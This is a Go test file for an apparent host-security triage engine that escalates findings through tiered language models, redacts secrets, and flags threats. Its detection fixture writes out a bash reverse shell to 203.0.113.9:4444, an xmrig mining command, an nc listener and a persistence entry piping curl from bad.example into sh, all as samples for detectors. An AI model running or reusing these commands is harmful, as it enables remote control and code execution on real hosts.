package sentinel

import (
	"context"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync/atomic"
	"testing"
)

func TestValidateURLs(t *testing.T) {
	t.Run("loopback validation", func(t *testing.T) {
		tests := []struct {
			name    string
			in      string
			wantErr bool
		}{
			{name: "ipv4 loopback", in: "http://127.0.0.1:8091"},
			{name: "ipv6 loopback", in: "http://[::1]:8080"},
			{name: "remote rejected", in: "http://10.0.0.5:8080", wantErr: true},
			{name: "hostname rejected", in: "http://localhost:8080", wantErr: true},
			{name: "https rejected", in: "https://127.0.0.1:8080", wantErr: true},
		}
		for _, tc := range tests {
			t.Run(tc.name, func(t *testing.T) {
				_, err := ValidateLoopbackURL(tc.in)
				if tc.wantErr && err == nil {
					t.Errorf("ValidateLoopbackURL(%q) = nil, want error", tc.in)
				}
				if !tc.wantErr && err != nil {
					t.Errorf("ValidateLoopbackURL(%q) unexpected error: %v", tc.in, err)
				}
			})
		}
	})

	t.Run("frontier validation", func(t *testing.T) {
		if _, err := ValidateFrontierURL("https://api.anthropic.com"); err != nil {
			t.Errorf("ValidateFrontierURL(https) error: %v", err)
		}
		if _, err := ValidateFrontierURL("http://api.example.com:80"); err == nil {
			t.Errorf("ValidateFrontierURL(remote http) = nil, want error")
		}
	})
}

func TestThreeTierEscalationLadder(t *testing.T) {
	newMockOpenAI := func(t *testing.T, replyJSON string, calls *atomic.Int32, sawBody *string) *httptest.Server {
		t.Helper()
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			calls.Add(1)
			raw, _ := io.ReadAll(r.Body)
			if sawBody != nil {
				*sawBody = string(raw)
			}
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(map[string]any{
				"choices": []map[string]any{
					{"message": map[string]string{"content": replyJSON}},
				},
			})
		}))
		t.Cleanup(srv.Close)
		return srv
	}

	t.Run("tier1 benign high-confidence short-circuits locally", func(t *testing.T) {
		var c1, c2, c3 atomic.Int32
		s1 := newMockOpenAI(t, `{"verdict":"benign","severity":"low","confidence":0.94,"escalate":false,"summary":"routine host ports"}`, &c1, nil)
		s2 := newMockOpenAI(t, `{"verdict":"benign","severity":"low","confidence":0.99,"escalate":false,"summary":"unused"}`, &c2, nil)
		s3 := newMockOpenAI(t, `{"verdict":"benign","severity":"low","confidence":0.99,"escalate":false,"summary":"unused"}`, &c3, nil)

		eng, err := NewEngine(Config{
			Enabled:          true,
			TinyEndpoint:     s1.URL,
			TinyModel:        "LFM2.5-350M-Q8_0",
			LocalEndpoint:    s2.URL,
			LocalModel:       "Qwen4-35B-A3B-Q4_K_M",
			FrontierEndpoint: s3.URL,
			FrontierModel:    "claude-frontier",
		}, s1.Client(), s3.Client())
		if err != nil {
			t.Fatalf("NewEngine: %v", err)
		}

		rep := eng.TriageSnapshot(context.Background(), HostSnapshot{
			AgentID:  "agent-1",
			Hostname: "mac-01",
			OpenPorts: []PortSummary{
				{Port: 8080, Protocol: "tcp", Process: "llama-server", BindAddr: "127.0.0.1"},
			},
		})
		if err := ValidateReport(rep); err != nil {
			t.Errorf("ValidateReport error: %v", err)
		}
		if rep.FinalTier != TierTiny || rep.Verdict != "benign" {
			t.Errorf("got tier=%s verdict=%s, want %s/benign", rep.FinalTier, rep.Verdict, TierTiny)
		}
		if c1.Load() != 1 || c2.Load() != 0 || c3.Load() != 0 {
			t.Errorf("calls = (%d,%d,%d), want (1,0,0)", c1.Load(), c2.Load(), c3.Load())
		}
	})

	t.Run("tier1 escalates to tier2 local then tier3 frontier with secret redaction", func(t *testing.T) {
		var c1, c2, c3 atomic.Int32
		var frontierReqBody string
		s1 := newMockOpenAI(t, `{"verdict":"suspicious","severity":"high","confidence":0.55,"escalate":true,"summary":"exposed reverse shell port"}`, &c1, nil)
		s2 := newMockOpenAI(t, `{"verdict":"malicious","severity":"critical","confidence":0.82,"escalate":true,"mitre_techniques":["T1059.004"],"summary":"active nc listener on 4444","proposed_actions":["Isolate host via ZDS Core after approval"]}`, &c2, nil)
		s3 := newMockOpenAI(t, `{"verdict":"malicious","severity":"critical","confidence":0.97,"escalate":false,"mitre_techniques":["T1059.004"],"summary":"Confirmed reverse shell listener on port 4444","proposed_actions":["Operator approve process kill and firewall block"]}`, &c3, &frontierReqBody)

		eng, err := NewEngine(Config{
			Enabled:                 true,
			TinyEndpoint:            s1.URL,
			TinyModel:               "LFM2.5-350M-Q8_0",
			LocalEndpoint:           s2.URL,
			LocalModel:              "Qwen4-35B-A3B-Q4_K_M",
			FrontierEndpoint:        s3.URL,
			FrontierModel:           "frontier-reasoner",
			EscalateCriticalToTier3: true,
		}, s1.Client(), s3.Client())
		if err != nil {
			t.Fatalf("NewEngine: %v", err)
		}

		rep := eng.TriageSnapshot(context.Background(), HostSnapshot{
			AgentID:  "agent-2",
			Hostname: "prod-web-02",
			OpenPorts: []PortSummary{
				{Port: 4444, Protocol: "tcp", Process: "nc", BindAddr: "0.0.0.0"},
			},
			Services: []ServiceBrief{
				{Name: "leaked_AKIAIOSFODNN7EXAMPLE_svc", Status: "running"},
			},
		})
		if err := ValidateReport(rep); err != nil {
			t.Errorf("ValidateReport error: %v", err)
		}
		if rep.FinalTier != TierFrontier || rep.Verdict != "malicious" || rep.Authorization != AuthorizationNoGrant {
			t.Errorf("unexpected report: tier=%s verdict=%s auth=%s", rep.FinalTier, rep.Verdict, rep.Authorization)
		}
		if c1.Load() != 1 || c2.Load() != 1 || c3.Load() != 1 {
			t.Errorf("calls = (%d,%d,%d), want (1,1,1)", c1.Load(), c2.Load(), c3.Load())
		}
		if len(rep.EscalationTrace) != 3 {
			t.Errorf("len(EscalationTrace) = %d, want 3", len(rep.EscalationTrace))
		}
		if strings.Contains(frontierReqBody, "AKIAIOSFODNN7EXAMPLE") {
			t.Errorf("frontier request leaked raw AWS key")
		}
	})
}

func TestEvaluateDeterministicSignalsBehavioralSurfaces(t *testing.T) {
	snap := HostSnapshot{
		OpenPorts: []PortSummary{
			{Port: 4444, Protocol: "tcp", Process: "nc", BindAddr: "0.0.0.0"},
		},
		Processes: []ProcessBrief{
			{PID: "412", Name: "bash", User: "www-data", CmdLine: "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"},
			{PID: "515", Name: "xmrig", User: "nobody", CmdLine: "/tmp/xmrig -o stratum+tcp://pool.example:3333"},
		},
		Connections: []NetConnBrief{
			{Protocol: "tcp", LocalAddr: "10.0.0.5:51234", RemoteAddr: "203.0.113.9:4444", State: "ESTABLISHED", PID: "412"},
			{Protocol: "tcp", LocalAddr: "127.0.0.1:50000", RemoteAddr: "127.0.0.1:4444", State: "ESTABLISHED", PID: "999"},
		},
		Persistence: []PersistenceEntry{
			{Kind: "launch_agent", Path: "/Users/test/Library/LaunchAgents/com.evil.plist", Target: "curl http://bad.example/p.sh | sh"},
		},
	}
	flags := EvaluateDeterministicSignals(snap)
	joined := strings.Join(flags, "\n")
	for _, want := range []string{
		"exposed_port:4444",
		"suspicious_listener_process:nc",
		"suspicious_process:reverse_shell_cmd",
		"suspicious_process:cryptominer_cmd",
		"suspicious_outbound:reverse_shell_default:203.0.113.9:4444",
		"suspicious_persistence:pipe_to_shell",
	} {
		if !strings.Contains(joined, want) {
			t.Errorf("EvaluateDeterministicSignals missing %q in %v", want, flags)
		}
	}
	if strings.Contains(joined, "127.0.0.1:4444") {
		t.Errorf("loopback connection should not trigger outbound C2 flag: %v", flags)
	}
}
